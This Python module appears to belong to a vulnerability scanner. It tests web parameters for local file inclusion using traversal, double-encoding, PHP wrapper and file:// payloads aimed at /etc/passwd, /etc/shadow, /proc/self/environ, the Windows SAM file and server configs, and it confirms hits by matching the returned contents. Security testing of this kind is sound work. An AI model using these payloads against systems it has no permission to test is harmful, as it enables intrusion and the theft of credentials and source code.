from __future__ import annotations

import logging
import re
import urllib.parse
from typing import Any

from framework.adapters.vuln_base import VulnTestAdapter, VulnTestResult

logger = logging.getLogger(__name__)

LFI_TRAVERSAL_PAYLOADS: list[tuple[str, str, str]] = [
    ("../../../../etc/passwd", "etc/passwd_content", r"root:.*:0:0:"),
    ("../../../../etc/hosts", "etc/hosts_content", r"127\.0\.0\.1\s+localhost"),
    ("../../../../etc/issue", "etc/issue_content", r"Ubuntu|Debian|CentOS|Fedora|Kali|Linux"),
    ("../../../../etc/shadow", "etc/shadow_content", r"root:\$"),
    ("../../../../etc/group", "etc/group_content", r"root:.*:0:"),
    ("../../../../proc/self/environ", "proc_environ", r"HOME=|PATH=|USER="),
    ("../../../../proc/self/cmdline", "proc_cmdline", r"[a-zA-Z]"),
    ("../../../../proc/version", "proc_version", r"Linux version"),
]

LFI_DOUBLE_ENCODING: list[tuple[str, str, str]] = [
    ("..%252f..%252f..%252f..%252fetc/passwd", "double_encoded_passwd", r"root:.*:0:0:"),
    ("..%252f..%252f..%252f..%252fetc/hosts", "double_encoded_hosts", r"127\.0\.0\.1"),
    ("%252e%252e%252fetc/passwd", "double_encoded_alt", r"root:"),
]

LFI_WINDOWS_PAYLOADS: list[tuple[str, str, str]] = [
    ("../../../../windows/win.ini", "win_ini", r"\[fonts\]|\[extensions\]"),
    ("../../../../windows/system32/drivers/etc/hosts", "win_hosts", r"127\.0\.0\.1"),
    ("../../../../boot.ini", "boot_ini", r"\[boot loader\]"),
    ("../../../../windows/repair/sam", "win_sam", r"Administrator"),
    ("../../../../windows/php.ini", "php_ini", r"PHP"),
]

LFI_WRAPPER_PAYLOADS: list[tuple[str, str, str]] = [
    ("php://filter/convert.base64-encode/resource=../../../../etc/passwd", "php_wrapper_passwd", r"cm9vdA=="),
    ("php://filter/read=convert.base64-encode/resource=index.php", "php_wrapper_index", r"PD9waHA"),
    ("file:///etc/passwd", "file_protocol_passwd", r"root:.*:0:0:"),
    ("file:///etc/hosts", "file_protocol_hosts", r"127\.0\.0\.1"),
]

LFI_CONFIG_FILES: list[tuple[str, str, str]] = [
    ("../../../../etc/apache2/apache2.conf", "apache_config", r"ServerRoot|DocumentRoot|<VirtualHost"),
    ("../../../../etc/nginx/nginx.conf", "nginx_config", r"server\s*{|listen|root"),
    ("../../../../etc/php.ini", "php_ini", r"allow_url_include|disable_functions"),
    ("../../../../etc/my.cnf", "mysql_config", r"\[mysqld\]|datadir|user"),
    ("../../../../etc/ssh/sshd_config", "ssh_config", r"Port |PermitRootLogin|PasswordAuthentication"),
]

LFI_SOURCE_DISCLOSURE: list[tuple[str, str, str]] = [
    ("../../../../var/www/html/index.php", "source_php", r"<\?php"),
    ("../../../../var/www/html/index.html", "source_html", r"<!DOCTYPE html|<html"),
    ("../../../../etc/nginx/sites-enabled/default", "nginx_site", r"server\s*\{|root|index"),
]

LFI_PARAM_NAMES = [
    "file", "page", "include", "inc", "load", "view", "template",
    "path", "doc", "folder", "root", "dir", "show", "content",
    "document", "language", "locale", "page_id", "id", "attachment",
    "download", "read", "upload", "img", "image", "icon",
]

LFI_KNOWN_FILE_CONTENT: dict[str, list[re.Pattern[str]]] = {
    "etc/passwd": [re.compile(r"root:.*:0:0:", re.I)],
    "etc/hosts": [re.compile(r"127\.0\.0\.1\s+localhost", re.I)],
    "etc/shadow": [re.compile(r"root:\$", re.I)],
    "etc/issue": [re.compile(r"Linux|Ubuntu|Debian|CentOS", re.I)],
    "win.ini": [re.compile(r"\[fonts\]", re.I)],
}


class LFIAdapter(VulnTestAdapter):
    capability_id = "lfi_detection"
    tool_name = "lfi"
    description = "Local File Inclusion detection via traversal, double encoding, wrappers, and source disclosure"

    def _run_tests(self, target: str, timeout: int = 120, **kwargs: Any) -> list[VulnTestResult]:
        results: list[VulnTestResult] = []
        params = self._get_params_dict(target)
        test_params = [k for k in params if k.lower() in LFI_PARAM_NAMES]

        if not test_params:
            test_params = list(params.keys())[:3]

        for param_name in test_params:
            logger.info("LFI: testing parameter %s on %s", param_name, target)

            result = self._test_traversal(target, param_name)
            if result:
                results.append(result)
                continue

            result = self._test_double_encoding(target, param_name)
            if result:
                results.append(result)
                continue

            result = self._test_wrappers(target, param_name)
            if result:
                results.append(result)
                continue

            result = self._test_windows(target, param_name)
            if result:
                results.append(result)
                continue

            result = self._test_config_files(target, param_name)
            if result:
                results.append(result)
                continue

            result = self._test_source_disclosure(target, param_name)
            if result:
                results.append(result)

        return results

    def _run_passive_tests(self, target: str, artifacts: list[dict[str, Any]], timeout: int = 120) -> list[VulnTestResult]:
        results: list[VulnTestResult] = []
        for artifact in artifacts:
            body = artifact.get("response", "")
            if not body:
                continue
            
            # Check for known file content
            for filename, patterns in LFI_KNOWN_FILE_CONTENT.items():
                for pattern in patterns:
                    if pattern.search(body):
                        results.append(VulnTestResult(
                            vulnerable=True,
                            vulnerability_type="LFI (Path Traversal)",
                            payload="N/A (Passive)",
                            parameter="unknown",
                            evidence=[{
                                "type": "known_file_detected",
                                "file": filename,
                                "pattern": pattern.pattern,
                                "body_snippet": body[:500],
                            }],
                            confidence=0.8,
                            severity="high",
                            request="Passive Analysis",
                            response=body[:2000],
                            status_code=artifact.get("status_code", 200),
                        ))
                        break
                if results and results[-1].vulnerability_type == "LFI (Path Traversal)":
                    break
        return results

    def _extract_params(self, target: str) -> dict[str, str]:
        return super()._extract_params(target, fallback={"file": "index.php"}, param_filter=LFI_PARAM_NAMES)

    def _build_test_url(self, base_url: str, param_name: str, payload: str) -> str:
        parsed = urllib.parse.urlparse(base_url)
        current = dict(urllib.parse.parse_qsl(parsed.query))
        if not current:
            current = {param_name: "1"}
        current[param_name] = payload
        new_query = urllib.parse.urlencode(current)
        return f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{new_query}"

    def _test_payload_group(
        self,
        target: str,
        param_name: str,
        payloads: list[tuple[str, str, str]],
        vuln_type: str,
        base_confidence: float,
        severity: str,
    ) -> VulnTestResult | None:
        for payload, evidence_type, pattern_str in payloads:
            test_url = self._build_test_url(target, param_name, payload)
            status, body, _ = self._make_request(test_url, timeout=min(self._timeout, 10))
            if status == 0 or status >= 500:
                continue

            pattern = re.compile(pattern_str, re.I)
            match = pattern.search(body)
            if match:
                curl = self._build_curl_command(test_url)
                return VulnTestResult(
                    vulnerable=True,
                    vulnerability_type=vuln_type,
                    payload=payload,
                    parameter=param_name,
                    evidence=[{
                        "type": evidence_type,
                        "pattern": pattern_str,
                        "body_snippet": self._extract_context(body, pattern_str, 200),
                    }],
                    confidence=base_confidence,
                    severity=severity,
                    request=f"GET {test_url}",
                    response=body[:2000],
                    status_code=status,
                    curl_command=curl,
                )

            if len(body) > 100 and status < 400:
                for known_name, known_patterns in LFI_KNOWN_FILE_CONTENT.items():
                    for kp in known_patterns:
                        if kp.search(body):
                            curl = self._build_curl_command(test_url)
                            return VulnTestResult(
                                vulnerable=True,
                                vulnerability_type=vuln_type,
                                payload=payload,
                                parameter=param_name,
                                evidence=[{
                                    "type": f"known_file_{known_name}",
                                    "body_snippet": body[:300],
                                }],
                                confidence=0.6,
                                severity=severity,
                                request=f"GET {test_url}",
                                response=body[:2000],
                                status_code=status,
                                curl_command=curl,
                            )
        return None

    def _test_traversal(self, target: str, param_name: str) -> VulnTestResult | None:
        return self._test_payload_group(
            target, param_name, LFI_TRAVERSAL_PAYLOADS,
            "LFI (Path Traversal)", 0.9, "high",
        )

    def _test_double_encoding(self, target: str, param_name: str) -> VulnTestResult | None:
        return self._test_payload_group(
            target, param_name, LFI_DOUBLE_ENCODING,
            "LFI (Double Encoding)", 0.85, "high",
        )

    def _test_wrappers(self, target: str, param_name: str) -> VulnTestResult | None:
        return self._test_payload_group(
            target, param_name, LFI_WRAPPER_PAYLOADS,
            "LFI (Wrapper)", 0.9, "critical",
        )

    def _test_windows(self, target: str, param_name: str) -> VulnTestResult | None:
        return self._test_payload_group(
            target, param_name, LFI_WINDOWS_PAYLOADS,
            "LFI (Windows Paths)", 0.85, "high",
        )

    def _test_config_files(self, target: str, param_name: str) -> VulnTestResult | None:
        return self._test_payload_group(
            target, param_name, LFI_CONFIG_FILES,
            "LFI (Configuration Disclosure)", 0.8, "high",
        )

    def _test_source_disclosure(self, target: str, param_name: str) -> VulnTestResult | None:
        return self._test_payload_group(
            target, param_name, LFI_SOURCE_DISCLOSURE,
            "LFI (Source Disclosure)", 0.7, "medium",
        )

    @staticmethod
    def _extract_context(text: str, pattern: str, window: int = 100) -> str:
        match = re.search(pattern, text, re.I)
        if not match:
            return text[:window]
        start = max(0, match.start() - window)
        end = min(len(text), match.end() + window)
        prefix = "..." if start > 0 else ""
        suffix = "..." if end < len(text) else ""
        return f"{prefix}{text[start:end]}{suffix}"
